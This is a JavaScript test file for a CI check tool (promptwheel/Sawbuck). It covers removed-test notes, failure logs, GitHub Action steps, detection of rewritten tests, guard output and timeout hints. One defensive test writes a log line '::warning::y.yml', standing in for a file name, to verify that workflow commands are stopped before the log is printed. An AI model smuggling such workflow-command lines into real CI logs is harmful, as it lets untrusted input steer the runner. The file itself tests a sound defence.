// test file (by its path, or by the tests its readable side holds) silences the notes; any other counts as holding none.
const twoAddedThenOut = (middle) => {
  const d = prRepo(); const base = rev(d);
  put(d, 'test/more.test.js', "const t=require('node:test');\nt.test('n1',()=>{})\nt.test('n2',()=>{})\n"); commitAll(d, 'two tests');
  middle(d); commitAll(d, 'something else');
  unlinkSync(join(d, 'test/more.test.js')); commitAll(d, 'take them out');
  const r = pw2(d, ['run', '--base', base, '--head', 'HEAD', '--no-record', '--json', '--pull-request']); return { r, rep: JSON.parse(r.out) };
};
test('a built bundle past 2 MiB, or a file whose name is not UTF-8, does not silence the note of tests added and taken out', () => {
  let { r, rep } = twoAddedThenOut((d) => put(d, 'dist/index.js', '// built\n' + 'x'.repeat(2.6 * 1024 * 1024) + '\n'));
  assert.deepEqual(rep.testsTakenOut && rep.testsTakenOut.names, ['n1', 'n2'], 'a big file that is not a test file'); assert.equal(r.code, 1, 'and on a pull request it is sent back');
  ({ r, rep } = twoAddedThenOut((d) => writeFileSync(Buffer.concat([Buffer.from(join(d, 'src', 'caf')), Buffer.from([0xe9]), Buffer.from('.js')]), 'exports.c = 1;\n')));   // a byte name: fs takes a Buffer
  assert.deepEqual(rep.testsTakenOut && rep.testsTakenOut.names, ['n1', 'n2'], 'a name that is not UTF-8');
});
test('a big source file whose readable side holds tests still silences the notes', () => {
  const d = prRepo(); put(d, 'src/helpers.js', "const t=require('node:test');\nt.test('h1',()=>{})\nt.test('h2',()=>{})\n"); commitAll(d, 'helpers with tests'); const base = rev(d);
  put(d, 'src/helpers.js', "const t=require('node:test');\nt.test('h1',()=>{})\nt.test('h2',()=>{})\n// " + 'x'.repeat(2.6 * 1024 * 1024) + '\n'); commitAll(d, 'grown past what the notes read');
  const { rep } = range(d, base); assert.equal(rep.testsGone, undefined); assert.equal(rep.testsTakenOut, undefined);
});


// The job's own log says what the comment says (2026-11-24, proof-bench/ship-vs-check): Claude Code's /ship watch read
// our failed check's log, not our comment (it reads no bot it was not told to), and found "no cause beyond a failed
// gate". The step that fails printed only an exit code.
test('the job log: a failed check says in plain text what its comment says, for an agent that reads only the log', () => {
  const p = plan({ report: sentBack(), exit: 1 });
  assert.ok(p.log, 'a failed check has words for its log');
  assert.match(p.log, /^Sawbuck: sent back$/m);
  assert.match(p.log, /Needs a look/);
  assert.match(p.log, /Put back what was removed, and push/, 'the way through, as the comment gives it');
  assert.match(p.log, /test_count/, 'the measure that moved');
  assert.doesNotMatch(p.log, /<!--|<details>|<summary>|<code>|<sub>|\*\*|^#+ /m, 'plain text: no markup');
  assert.doesNotMatch(p.log, /\bunchanged\b/, 'only the measures that moved');
  assert.equal(plan({ report: prRep(), exit: 0 }).log, '', 'a pass says nothing');
  assert.ok(plan({ report: sentBack(), exit: 1, comment: 'false' }).log, 'with comments off the log still speaks');
  assert.match(plan({ report: null, exit: 64, error: 'promptwheel: base ref "x" is not in this clone\n' }).log, /could not run[\s\S]*base ref "x" is not in this clone/);
});
test('pr-comment --log writes those words for the step that fails, and nothing on a pass', () => {
  const d = mkdtempSync(join(TMP_ROOT, 'prl-')); const f = (n) => join(d, n);
  writeFileSync(f('report.json'), JSON.stringify(sentBack())); writeFileSync(f('comments.jsonl'), '');
  const run = (...a) => spawnSync('node', [ENGINE, 'pr-comment', '--report', f('report.json'), '--comments', f('comments.jsonl'), '--key', KEY, '--body', f('body.md'), '--log', f('log.txt'), ...a], { encoding: 'utf8' });
  let r = run('--exit', '1'); assert.equal(r.status, 0, r.stderr); assert.match(readFileSync(f('log.txt'), 'utf8'), /^Sawbuck: sent back$/m);
  writeFileSync(f('report.json'), JSON.stringify(prRep())); r = run('--exit', '0'); assert.equal(r.status, 0, r.stderr); assert.equal(readFileSync(f('log.txt'), 'utf8'), '');
  rmSync(d, { recursive: true, force: true });
});
test('the Action: the step that fails prints the words and raises one annotation, so a failed check says why', () => {
  const action = readFileSync(join(dirname(ENGINE), '..', 'action.yml'), 'utf8');
  assert.match(action, /pr-comment [\s\S]*--log "\$RUNNER_TEMP\/promptwheel\.log"/, 'the gate step writes the words');
  const last = action.slice(action.lastIndexOf('GATE_EXIT: ${{ steps.gate.outputs.exit }}'));
  assert.match(last, /cat "\$RUNNER_TEMP\/promptwheel\.log"/, 'the failing step prints them');
  assert.match(last, /::error title=Sawbuck/, 'and raises one annotation');
});
test('the Action: the final step keeps its exit when the words are missing, and comment-only still passes', (t) => {
  if (spawnSync('bash', ['-c', 'true']).status !== 0) return t.skip('no bash here');
  const action = readFileSync(join(dirname(ENGINE), '..', 'action.yml'), 'utf8');
  const lines = action.slice(action.lastIndexOf('GATE_EXIT: ${{ steps.gate.outputs.exit }}')).split('\n');
  const at = lines.findIndex((l) => /^\s+run: \|$/.test(l)); assert.ok(at > 0, 'the final step has a run block');
  const body = []; for (const l of lines.slice(at + 1)) { if (l.trim() && !l.startsWith('        ')) break; body.push(l.slice(8)); }
  const d = mkdtempSync(join(TMP_ROOT, 'fin-')); const script = join(d, 'final.sh'); writeFileSync(script, body.join('\n') + '\n');
  // as GitHub runs a step with `shell: bash`
  const run = (env) => spawnSync('bash', ['--noprofile', '--norc', '-eo', 'pipefail', script], { encoding: 'utf8', env: { PATH: process.env.PATH, RUNNER_TEMP: d, INCONCLUSIVE: 'fail', COMMENT_ONLY: 'false', ...env } });
  // no words written (pr-comment stopped before it wrote them): the exits of 0.8.20, never 1 for a missing file
  let r = run({ GATE_EXIT: '1', COMMENT_ONLY: 'true' }); assert.equal(r.status, 0, 'comment-only passes whatever happened: ' + r.stdout + r.stderr); assert.match(r.stdout, /comment-only mode/);
  r = run({ GATE_EXIT: '3' }); assert.equal(r.status, 3, r.stdout + r.stderr);
  r = run({ GATE_EXIT: '1' }); assert.equal(r.status, 1, r.stdout + r.stderr); assert.match(r.stdout, /^::error title=Sawbuck sent this back::exit 1$/m);
  r = run({ GATE_EXIT: '0' }); assert.equal(r.status, 0, r.stdout + r.stderr); assert.equal(r.stdout, '');
  // with the words: printed, then one annotation that carries them on one line
  writeFileSync(join(d, 'promptwheel.log'), 'Sawbuck: sent back\n  tests_pass  1  0\n100% sure\n');
  r = run({ GATE_EXIT: '1' }); assert.equal(r.status, 1, r.stdout + r.stderr); assert.match(r.stdout, /^Sawbuck: sent back$/m);
  assert.match(r.stdout, /^::error title=Sawbuck sent this back::Sawbuck: sent back%0A  tests_pass  1  0%0A100%25 sure$/m);
  r = run({ GATE_EXIT: '1', COMMENT_ONLY: 'true' }); assert.equal(r.status, 0, r.stdout + r.stderr); assert.match(r.stdout, /^::warning title=Sawbuck would have sent this back::Sawbuck: sent back%0A/m);
  rmSync(d, { recursive: true, force: true });
});
test('the Action: the log is printed with workflow commands stopped, so a file name in it cannot speak to the runner', (t) => {
  if (spawnSync('bash', ['-c', 'true']).status !== 0) return t.skip('no bash here');
  const action = readFileSync(join(dirname(ENGINE), '..', 'action.yml'), 'utf8');
  const lines = action.slice(action.lastIndexOf('GATE_EXIT: ${{ steps.gate.outputs.exit }}')).split('\n');
  const at = lines.findIndex((l) => /^\s+run: \|$/.test(l));
  const body = []; for (const l of lines.slice(at + 1)) { if (l.trim() && !l.startsWith('        ')) break; body.push(l.slice(8)); }
  const d = mkdtempSync(join(TMP_ROOT, 'fin-')); const script = join(d, 'final.sh'); writeFileSync(script, body.join('\n') + '\n');
  const run = (env) => spawnSync('bash', ['--noprofile', '--norc', '-eo', 'pipefail', script], { encoding: 'utf8', env: { PATH: process.env.PATH, RUNNER_TEMP: d, INCONCLUSIVE: 'fail', COMMENT_ONLY: 'false', ...env } });
  // git allows a line break in a file name, and the comment names files as they are
  writeFileSync(join(d, 'promptwheel.log'), 'Sawbuck: sent back\n  .github/workflows/x\n::warning::y.yml\n');
  for (const env of [{ GATE_EXIT: '1' }, { GATE_EXIT: '1', COMMENT_ONLY: 'true' }]) {
    const out = run(env).stdout.split('\n');
    const i = out.findIndex((l) => /^::stop-commands::\S{16,}$/.test(l)); assert.ok(i >= 0, out.join('\n'));
    const tok = out[i].slice('::stop-commands::'.length); const j = out.indexOf(`::${tok}::`);
    const inj = out.indexOf('::warning::y.yml');
    assert.ok(i < inj && inj < j, 'the line from the log sits between the stop and the resume: ' + out.join('\n'));
  }
  rmSync(d, { recursive: true, force: true });
});
test('types: a CommentPlan built by hand needs no log', () => {
  assert.match(readFileSync(join(dirname(ENGINE), 'promptwheel.d.ts'), 'utf8'), /\n  log\?: string;/);
});

// The c-none pattern (proof-bench/ship-vs-check, 2026-11-24): the person's commit changed the source and broke a test the
// base had; a later commit rewrote that test to the new result. Over the whole pull request it read green to green, and
// the check passed it. On a pull request it is now a note; where the contract says "testRewrites": "ask", a guard.
const rewrittenRepo = (contract = null) => {
  const d = prRepo();
  if (contract) { pw(d, ['init']); const p = join(d, 'promptwheel.config.json'); const c = JSON.parse(readFileSync(p, 'utf8')); Object.assign(c, contract); writeFileSync(p, JSON.stringify(c, null, 2) + '\n'); commitAll(d, 'the contract'); }
  const base = rev(d);
  put(d, 'src/a.js', 'exports.f = () => 2\n'); commitAll(d, 'f returns two now'); const c1 = gitIn(d, 'rev-parse', '--short', 'HEAD');
  put(d, 'test/a.test.js', NODE_TEST("require('../src/a.js').f(), 2")); commitAll(d, 'align the test with two'); const c2 = gitIn(d, 'rev-parse', '--short', 'HEAD');
  return { d, base, c1, c2 };
};
test('on a pull request, a test the base had, rewritten after an earlier commit changed the source and broke it, is a note that names it', () => {
  const { d, base, c1, c2 } = rewrittenRepo();
  const { code, rep } = range(d, base, 'HEAD', '--pull-request');
  assert.equal(code, 0); assert.equal(rep.verdict, 'pass', 'a plain contract: a note, not a verdict');
  assert.deepEqual(rep.testsRewritten, { tests: ['test/a.test.js'], more: 0, at: c2, after: c1 });
  const md = renderMarkdown(rep);
  assert.match(md, /> ℹ️ \*\*Note:\*\* a later commit of this pull request \(`[0-9a-f]{7,}`\) rewrote a test the base branch had, after an earlier commit \(`[0-9a-f]{7,}`\) changed the source, and the base branch's tests fail on this pull request's source: `test\/a\.test\.js`\./);
  assert.equal(conformsToContract(rep).ok, true);
  assert.equal(engineNow.commentPlan({ key: KEY, comments: [], report: rep, exit: 0 }).action, 'create', 'the comment speaks on a pass that holds the note');
});
test('where the contract says "testRewrites": "ask", that pull request is sent back, and a person\'s reason lets it through', () => {
  const { d, base } = rewrittenRepo({ testRewrites: 'ask' });
  const r = pw2(d, ['run', '--base', base, '--head', 'HEAD', '--no-record', '--json', '--pull-request']); const rep = JSON.parse(r.out);
  assert.equal(r.code, 1, r.err); assert.equal(rep.verdict, 'fail');
  assert.ok(rep.metrics.some((m) => m.name === 'tests_rewritten' && m.status === 'regressed'));
  assert.equal(conformsToContract(rep).ok, true, JSON.stringify(conformsToContract(rep).errors || conformsToContract(rep)));
  const md = renderMarkdown(rep);
  assert.match(md, /> ✋ \*\*Needs a look:\*\* a later commit of this pull request \(`[0-9a-f]{7,}`\) rewrote a test the base branch had/);
  assert.doesNotMatch(md, /ℹ️ \*\*Note:\*\* a later commit of this pull request/, 'not said twice');
  assert.match(md, /sawbuck-allow:/, 'the way out follows');
  const ok = range(d, base, 'HEAD', '--pull-request', '--allow', 'the rule changed: two is right now, so the tests change');
  assert.equal(ok.code, 0); assert.ok(ok.rep.allowed && (ok.rep.allowed.cleared || []).includes('tests_rewritten'));
});
test('a rewritten test is not this rule\'s when source and test change in one commit, off a pull request, or when the base\'s tests still pass', () => {
  let d = prRepo(); let base = rev(d);
  put(d, 'src/a.js', 'exports.f = () => 2\n'); put(d, 'test/a.test.js', NODE_TEST("require('../src/a.js').f(), 2")); commitAll(d, 'two, and its test');
  assert.equal(range(d, base, 'HEAD', '--pull-request').rep.testsRewritten, undefined, 'one commit: an ordinary change of behaviour');
  ({ d, base } = rewrittenRepo());
  assert.equal(range(d, base).rep.testsRewritten, undefined, 'only on a pull request');
  d = prRepo(); base = rev(d);
  put(d, 'src/a.js', 'exports.f = () => 1\nexports.g = () => 3\n'); commitAll(d, 'add g');
  put(d, 'test/a.test.js', NODE_TEST("require('../src/a.js').f(), 1") + "require('node:test').test('g', () => require('node:assert').equal(require('../src/a.js').g(), 3))\n"); commitAll(d, 'test g');
  assert.equal(range(d, base, 'HEAD', '--pull-request').rep.testsRewritten, undefined, 'the base\'s tests pass on the new source');
});
test('the rewritten-test reader: capped like the others, the source split asked only where needed, a git error is no note', () => {
  const { d, base, c1, c2 } = rewrittenRepo();
  const full = (x) => gitIn(d, 'rev-parse', x);
  const steps = [{ base, head: full(c1) }, { base: full(c1), head: full(c2) }];
  let calls = 0;
  const split = (a, b) => { calls++; const names = gitIn(d, 'diff', '--name-only', a, b).split('\n').filter(Boolean); return { source: names.filter((f) => f.startsWith('src/')), nonSource: names.filter((f) => !f.startsWith('src/')) }; };
  assert.deepEqual(engineNow.testsRewrittenAfter(d, steps, split), { tests: ['test/a.test.js'], more: 0, at: c2, after: c1 });
  assert.equal(calls, 1, 'one split: the commit before the rewrite (the first reader asked for three)');
  calls = 0;
  assert.equal(engineNow.testsRewrittenAfter(d, Array.from({ length: 61 }, () => steps[0]), split), null, 'more than 60 commits: no note');
  assert.equal(calls, 0, 'and nothing asked');
  assert.equal(engineNow.testsRewrittenAfter(d, steps, () => { throw new Error('fatal: unable to read tree'); }), null, 'a git error is no note');
  // through the whole run: a commit of the pull request whose tree git cannot read (a damaged or partial clone)
  const r2 = rewrittenRepo(); const tree = gitIn(r2.d, 'rev-parse', `${r2.c1}^{tree}`); const obj = join(r2.d, '.git', 'objects', tree.slice(0, 2), tree.slice(2));
  assert.ok(existsSync(obj), 'the tree is a loose object here'); rmSync(obj);
  const r = pw2(r2.d, ['run', '--base', r2.base, '--head', 'HEAD', '--no-record', '--json', '--pull-request']);
  assert.equal(r.code, 0, r.err || r.out); assert.equal(JSON.parse(r.out).testsRewritten, undefined);
});
test('a pull request that writes "testRewrites": "ask" into its own contract is held by it: the stricter of the base\'s and its own', () => {
  const d = prRepo(); pw(d, ['init']); commitAll(d, 'the contract'); const base = rev(d);
  const p = join(d, 'promptwheel.config.json'); const c = JSON.parse(readFileSync(p, 'utf8')); c.testRewrites = 'ask'; writeFileSync(p, JSON.stringify(c, null, 2) + '\n');
  put(d, 'src/a.js', 'exports.f = () => 2\n'); commitAll(d, 'f returns two now, and the contract asks');
  put(d, 'test/a.test.js', NODE_TEST("require('../src/a.js').f(), 2")); commitAll(d, 'align the test with two');
  const r = pw2(d, ['run', '--base', base, '--head', 'HEAD', '--no-record', '--json', '--pull-request']); const rep = JSON.parse(r.out);
  assert.ok(rep.metrics.some((m) => m.name === 'tests_rewritten' && m.status === 'regressed'), JSON.stringify(rep.metrics.map((m) => [m.name, m.status])));
});

// ---------------------------------------------------------------- 0.8.28: a guard that fails in the clean copy says why
// site-review's note of 2026-12-11 (32c6ce68): one repo's check read "ran and failed before and after this change" on
// every pull request for months while its suite passed. Finding out why took about ten CI rounds, because nothing in a
// run showed what the command had printed, which folders the clean copy lacked, or which contract had been read.
const { commentPlan: planOf28 } = await import('../bin/promptwheel.mjs');
const repo28 = (cfg) => {
  const d = mkdtempSync(join(tmpdir(), 'pw-why-'));
  const g = (...a) => execFileSync('git', a, { cwd: d });
  g('init', '-q'); g('config', 'user.email', 't@t'); g('config', 'user.name', 't');
  const put = (f, c) => { mkdirSync(dirname(join(d, f)), { recursive: true }); writeFileSync(join(d, f), c); };
  put('.gitignore', 'node_modules\n.promptwheel/\n');
  if (cfg) put('promptwheel.config.json', JSON.stringify(cfg));
  return { d, put, g };
};
const run28 = (d, ...extra) => { const r = spawnSync('node', [ENGINE, 'run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record', ...extra], { cwd: d, encoding: 'utf8', env: BARE_ENV }); return { code: r.status, out: `${r.stdout}${r.stderr}` }; };
const SUITE28 = { name: 'tests_pass', cmd: 'node suite.js', extract: 'exit', direction: 'pass', guard: true };
// 30 numbered lines, one of 1,000 characters, and a coloured error: 32 lines, so the last 20 begin at "line 13"
const FAILS28 = "for (let i = 1; i <= 30; i++) console.log('line ' + i);\nconsole.log('x'.repeat(1000));\nconsole.error('\\u001b[31mAssertionError: the client is a mock\\u001b[0m');\nprocess.exit(1);\n";

test('0.8.28: a guard that ran and failed at both refs shows the last 20 lines it printed: in the terminal, in --json (output) and in the step\'s log, and never in the comment or the summary', () => {
  const { d, put } = repo28({ linkNodeModules: false, metrics: [SUITE28] });
  put('suite.js', FAILS28); put('a.js', '1\n'); commitAll(d, 'base'); put('a.js', '2\n'); commitAll(d, 'head');
  const human = run28(d), json = run28(d, '--json'); rmSync(d, { recursive: true, force: true });
  assert.equal(human.code, 3, human.out);
  assert.match(human.out, /"tests_pass" ran and failed before and after this change/);
  assert.match(human.out, /"tests_pass", the last 20 lines it printed at the head ref:\n +\| line 13\n/);
  assert.match(human.out, /\n +\| AssertionError: the client is a mock\n/, 'the colour codes are taken out');
  assert.doesNotMatch(human.out, /\| line 12\n|\u001b\[31m/);
  const rep = JSON.parse(json.out), m = rep.metrics[0];
  assert.equal(m.output.at, 'head'); assert.equal(m.output.lines.length, 20);
  assert.equal(m.output.lines[0], 'line 13'); assert.equal(m.output.lines[19], 'AssertionError: the client is a mock');
  assert.ok(m.output.lines[18].length <= 300 && m.output.lines[18].endsWith('…'), 'a long line is cut');
  assert.equal(conformsToContract(rep).ok, true);
  assert.equal(conformsToContract({ ...rep, metrics: [{ ...m, output: { at: 'head', lines: 'line 13' } }] }).ok, false, 'output.lines is a list of lines');
  for (const inconclusive of [undefined, 'pass']) {
    const plan = planOf28({ report: rep, exit: 3, inconclusive });
    assert.match(plan.log, /"tests_pass", the last 20 lines it printed at the head ref:\n +\| line 13\n/, `inconclusive: ${inconclusive}`);
    assert.match(plan.log, /\| AssertionError: the client is a mock/);
    for (const part of ['body', 'summary']) assert.doesNotMatch(plan[part], /the client is a mock|line 13/, `${part}: what a command printed stays in the log, where the runner hides its secrets`);
  }
});

test('0.8.28: a guard that passed before and fails after shows the head\'s last lines too; a guard that passes, and a count whose command exits nonzero by design, carry none', () => {
  const { d, put } = repo28({ linkNodeModules: false, metrics: [SUITE28, { name: 'lint', cmd: 'echo 3; exit 1', extract: 'number', allowNonzero: true, direction: 'down' }] });
  put('suite.js', "console.log('ok');\n"); commitAll(d, 'base'); put('suite.js', "console.log('1 failing');\nprocess.exit(1);\n"); commitAll(d, 'head');
  const human = run28(d), rep = JSON.parse(run28(d, '--json').out);
  assert.equal(human.code, 1, human.out); assert.equal(rep.metrics[0].status, 'regressed');
  assert.deepEqual(rep.metrics[0].output, { at: 'head', lines: ['1 failing'] });
  assert.match(human.out, /"tests_pass", the last line it printed at the head ref:\n +\| 1 failing\n/);
  assert.equal(rep.metrics[1].output, undefined, 'a count that exits nonzero by design is not a failure');
  assert.equal(conformsToContract(rep).ok, true);
  put('suite.js', "console.log('ok');\n"); commitAll(d, 'the suite passes again'); put('a.js', '1\n'); commitAll(d, 'a change beside a passing suite');
  const ok = JSON.parse(run28(d, '--json').out); rmSync(d, { recursive: true, force: true });
  assert.equal(ok.verdict, 'pass'); assert.equal(ok.metrics[0].output, undefined); assert.equal(ok.notLinked, undefined);
});

test('0.8.28: a declared linkDirs that leaves out a workspace\'s own node_modules is named beside the guard that failed for want of it, and not once the guard passes', () => {
  const { d, put } = monoRepo();
  const contract = (linkDirs) => put('promptwheel.config.json', JSON.stringify({ linkDirs, metrics: [{ name: 'tests_pass', cmd: 'node --test', extract: 'exit', direction: 'pass', guard: true }] }));
  contract(['node_modules']); commitAll(d, 'a contract that names the root folder only');
  put('packages/util/index.js', 'exports.add=(a,b)=>a+b\n'); commitAll(d, 'fix add');
  const human = run28(d), rep = JSON.parse(run28(d, '--json').out);
  assert.equal(rep.verdict, 'inconclusive', human.out); assert.equal(rep.metrics[0].inert, true);
  assert.deepEqual(rep.notLinked, { byLinkDirs: ['apps/web/node_modules'] });
  const said = /linkDirs in promptwheel\.config\.json is set, so the clean copy gets only what it names\. Not linked, though it would be with no linkDirs: apps\/web\/node_modules/;
  assert.match(human.out, said); assert.match(planOf28({ report: rep, exit: 3 }).log, said);
  assert.equal(conformsToContract(rep).ok, true);
  assert.equal(conformsToContract({ ...rep, notLinked: { byLinkDirs: 'apps/web/node_modules' } }).ok, false, 'notLinked holds lists of paths');
  contract(['node_modules', 'apps/web/node_modules']); commitAll(d, 'name both'); put('apps/web/src/extra.js', '1\n'); commitAll(d, 'a change under the contract that names both');
  const ok = JSON.parse(run28(d, '--json').out); rmSync(d, { recursive: true, force: true });
  assert.equal(ok.verdict, 'pass'); assert.equal(ok.notLinked, undefined, 'nothing is said beside a guard that ran');
});

test('0.8.28: a tool\'s own folder inside node_modules (.prisma) is still not linked, and is named beside the guard that failed without it; a setup makes it in the copy and never writes into the real one', () => {
  const guard = { name: 'tests_pass', cmd: 'grep -q generated node_modules/.prisma/client/index.js', extract: 'exit', direction: 'pass', guard: true };
  const { d, put } = repo28({ metrics: [guard] });
  // laid out the way pnpm does it (the store under .pnpm, a package a link into it), with a generated client and a cache
  put('node_modules/.pnpm/dep@1.0.0/node_modules/dep/index.js', 'module.exports = 7\n');
  symlinkSync('.pnpm/dep@1.0.0/node_modules/dep', join(d, 'node_modules/dep'));
  put('node_modules/.modules.yaml', 'layoutVersion: 5\n'); put('node_modules/.prisma/client/index.js', '// generated here\n'); put('node_modules/.cache/y', 'y');
  put('a.txt', '1'); commitAll(d, 'a'); put('a.txt', '2'); commitAll(d, 'b');
  const human = run28(d), rep = JSON.parse(run28(d, '--json').out);
  assert.equal(rep.verdict, 'inconclusive', human.out); assert.equal(rep.metrics[0].ran, 'both');
  assert.deepEqual(rep.notLinked, { own: ['node_modules/.cache', 'node_modules/.prisma'] });
  assert.match(human.out, /Not linked into the clean copy, as a tool's own folder inside node_modules never is: node_modules\/\.cache, node_modules\/\.prisma\. If a guard needs one, make it there with setup/);
  assert.equal(conformsToContract(rep).ok, true);
  // linking it would be the wrong cure: the setup that makes it in the copy would then write into the real folder
  put('promptwheel.config.json', JSON.stringify({ setup: 'mkdir -p node_modules/.prisma/client && echo "// generated in the copy" > node_modules/.prisma/client/index.js', metrics: [guard] }));
  commitAll(d, 'a setup that makes the client'); put('a.txt', '3'); commitAll(d, 'c');
  const ok = JSON.parse(run28(d, '--json').out);
  assert.equal(ok.verdict, 'pass'); assert.equal(ok.notLinked, undefined);
  assert.equal(readFileSync(join(d, 'node_modules/.prisma/client/index.js'), 'utf8'), '// generated here\n', 'the real folder is as it was');
  rmSync(d, { recursive: true, force: true });
});

test('0.8.28: a run that reads a contract in this folder that is not the one at the head says so; a run where the two agree, and a run on uncommitted changes, say nothing', () => {
  const lines = { name: 'lines', cmd: 'wc -l < app.js', extract: 'number', direction: 'down' };
  const { d, put, g } = repo28({ linkNodeModules: false, metrics: [TODOS] });
  put('app.js', 'a // TODO\n'); commitAll(d, 'base');
  put('app.js', 'a\n'); put('promptwheel.config.json', JSON.stringify({ linkNodeModules: false, metrics: [TODOS, lines] })); commitAll(d, 'head: a second measure');
  const same = run28(d), sameRep = JSON.parse(run28(d, '--json').out);
  assert.doesNotMatch(same.out, /as it is in this folder/); assert.equal(sameRep.contract, undefined);
  g('checkout', '-q', 'HEAD~1', '--', 'promptwheel.config.json');   // the folder now holds the base's contract, as a checkout of the base branch does
  const human = run28(d), rep = JSON.parse(run28(d, '--json').out);
  assert.match(human.out, /measured with promptwheel\.config\.json as it is in this folder, which is not the one at [0-9a-f]{7,}/);
  assert.deepEqual(rep.contract, { from: 'folder', matchesHead: false });
  assert.deepEqual(rep.metrics.map((m) => m.name), ['todos'], 'and it is the folder\'s contract that was measured');
  assert.equal(conformsToContract(rep).ok, true);
  assert.equal(conformsToContract({ ...rep, contract: 'folder' }).ok, false);
  const working = spawnSync('node', [ENGINE, 'run', '--working', '--no-record', '--json'], { cwd: d, encoding: 'utf8', env: BARE_ENV });
  assert.equal(JSON.parse(working.stdout).contract, undefined, 'uncommitted changes are measured with the contract they hold');
  rmSync(d, { recursive: true, force: true });
});

test('0.8.28: the last old words are gone: a base cache inside the repository is refused without "goalpost", the example workflow\'s job is "check", and the plugin\'s skill is check, not gate', () => {
  const d = tmpRepo([TODOS]);
  writeFileSync(join(d, 'app.js'), 'a // TODO\n'); commitAll(d, 'base'); writeFileSync(join(d, 'app.js'), 'a\n'); commitAll(d, 'head');
  const r = pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record', '--base-cache', 'kept']); rmSync(d, { recursive: true, force: true });
  assert.match(r.out, /--base-cache needs a folder outside the repository/); assert.doesNotMatch(r.out, /goalpost/i);
  const root = join(dirname(ENGINE), '..'), text = (f) => readFileSync(join(root, f), 'utf8');
  assert.match(text('examples/github-action.yml'), /^  check:$/m); assert.doesNotMatch(text('examples/github-action.yml'), /outcome-gate/);
  assert.ok(existsSync(join(root, 'plugins/promptwheel/skills/check/SKILL.md')), 'the skill is promptwheel:check');
  assert.ok(!existsSync(join(root, 'plugins/promptwheel/skills/gate')), 'and no skill is named gate');
  for (const f of ['README.md', 'plugins/promptwheel/README.md', 'plugins/promptwheel/skills/setup/SKILL.md']) assert.doesNotMatch(text(f), /\/promptwheel:gate/, f);
  assert.doesNotMatch(text('README.md'), /goalpost/i);
});

// sawbuck's own check, 2026-12-13: its suite takes 13 minutes, each measured command is stopped at 300 s (timeoutSec's
// default), and the check said its tests "never ran ... its command needs a build/deps first, or is not your real test
// command". Three releases through the lane read "couldn't tell" for it and nobody was told why. A command stopped at
// its time limit says so, and names the field that raises the limit.
const SLOW = { name: 'tests_pass', cmd: 'sleep 2; exit 0', extract: 'exit', direction: 'pass', guard: true };
test('a guard stopped at its time limit at both refs says so and names timeoutSec: in the terminal and in --json (cause, limitSec)', () => {
  const { d, put } = repo28({ linkNodeModules: false, metrics: [{ ...SLOW, timeoutSec: 1 }] });
  put('a.js', '1\n'); commitAll(d, 'base'); put('a.js', '2\n'); commitAll(d, 'head');
  const human = run28(d), json = run28(d, '--json'); rmSync(d, { recursive: true, force: true });
  assert.equal(human.code, 3, human.out);
  assert.match(human.out, /"tests_pass" was stopped at its time limit \(1 s\) before it finished, at both refs, so it measured nothing here\. If it needs longer, set "timeoutSec" \(seconds\) on this metric in promptwheel\.config\.json, then check again/);
  assert.doesNotMatch(human.out, /never ran|needs a build\/deps first|not your real test command/, 'the old hint sends a person to the wrong fix');
  const m = JSON.parse(json.out).metrics.find((x) => x.name === 'tests_pass');
  assert.equal(m.inert, true); assert.equal(m.cause, 'timed-out'); assert.equal(m.limitSec, 1); assert.equal(m.ran, undefined, 'a command stopped at its limit did not run to an answer');
});
test('the same command inside a longer limit is measured, and a command that fails by itself is still "failing"', () => {
  const ok = repo28({ linkNodeModules: false, metrics: [{ ...SLOW, timeoutSec: 30 }] });
  ok.put('a.js', '1\n'); commitAll(ok.d, 'base'); ok.put('a.js', '2\n'); commitAll(ok.d, 'head');
  const r = run28(ok.d, '--json'); rmSync(ok.d, { recursive: true, force: true });
  const m = JSON.parse(r.out).metrics.find((x) => x.name === 'tests_pass');
  assert.equal(r.code, 0, r.out); assert.equal(m.before, 1); assert.equal(m.after, 1); assert.equal(m.inert, undefined); assert.equal(m.cause, undefined);
  const red = repo28({ linkNodeModules: false, metrics: [{ ...SLOW, cmd: 'exit 1', timeoutSec: 30 }] });
  red.put('a.js', '1\n'); commitAll(red.d, 'base'); red.put('a.js', '2\n'); commitAll(red.d, 'head');
  const f = run28(red.d, '--json'), fh = run28(red.d); rmSync(red.d, { recursive: true, force: true });
  const fm = JSON.parse(f.out).metrics.find((x) => x.name === 'tests_pass');
  assert.equal(fm.cause, 'failing'); assert.equal(fm.limitSec, undefined); assert.doesNotMatch(fh.out, /time limit/);
});
test('stopped at its limit at one ref and failing at the other: the line names the ref that was stopped', () => {
  const mk = (baseSh, headSh) => {
    const { d, put } = repo28({ linkNodeModules: false, metrics: [{ ...SLOW, cmd: 'sh run.sh', timeoutSec: 1 }] });
    put('run.sh', baseSh); commitAll(d, 'base'); put('run.sh', headSh); commitAll(d, 'head');
    const human = run28(d), json = run28(d, '--json'); rmSync(d, { recursive: true, force: true });
    return { out: human.out, m: JSON.parse(json.out).metrics.find((x) => x.name === 'tests_pass') };
  };
  const a = mk('sleep 2\n', 'exit 1\n');   // the base is stopped, the head runs and fails
  assert.equal(a.m.inert, true, a.out); assert.equal(a.m.ran, 'head'); assert.equal(a.m.cause, 'timed-out'); assert.equal(a.m.limitSec, 1);
  assert.match(a.out, /"tests_pass" was stopped at its time limit \(1 s\) before it finished, at the base ref \(it ran and failed at the head ref\), so it measured nothing here/);
  const b = mk('exit 1\n', 'sleep 2\n');   // the head is stopped, the base ran and failed
  assert.equal(b.m.inert, true, b.out); assert.equal(b.m.ran, 'base'); assert.equal(b.m.cause, 'timed-out');
  assert.match(b.out, /"tests_pass" was stopped at its time limit \(1 s\) before it finished, at the head ref \(it ran and failed at the base ref\), so it measured nothing here/);
});
// promptwheel's own dogfood, 2026-12-22: its guard counts passing tests (a number, not pass/fail), the suite ran past the
// 300 s default at both refs, and the gate said "a guarded metric regressed (beyond noise)" and "loosen that guard":
// the wrong cause and the wrong fix. The hint above was only for a pass/fail guard. A counting guard stopped at its
// limit is unmeasurable, still fails (nothing was measured, so nothing passes), and says why and what raises the limit.
const COUNT = { name: 'tests_passing', cmd: 'sh count.sh', extract: 'number', direction: 'up', guard: true, timeoutSec: 1 };
const count28 = (baseSh, headSh) => {
  const { d, put } = repo28({ linkNodeModules: false, metrics: [COUNT] });
  put('count.sh', baseSh); commitAll(d, 'base'); put('count.sh', headSh); commitAll(d, 'head');
  const human = run28(d), json = run28(d, '--json'); rmSync(d, { recursive: true, force: true });
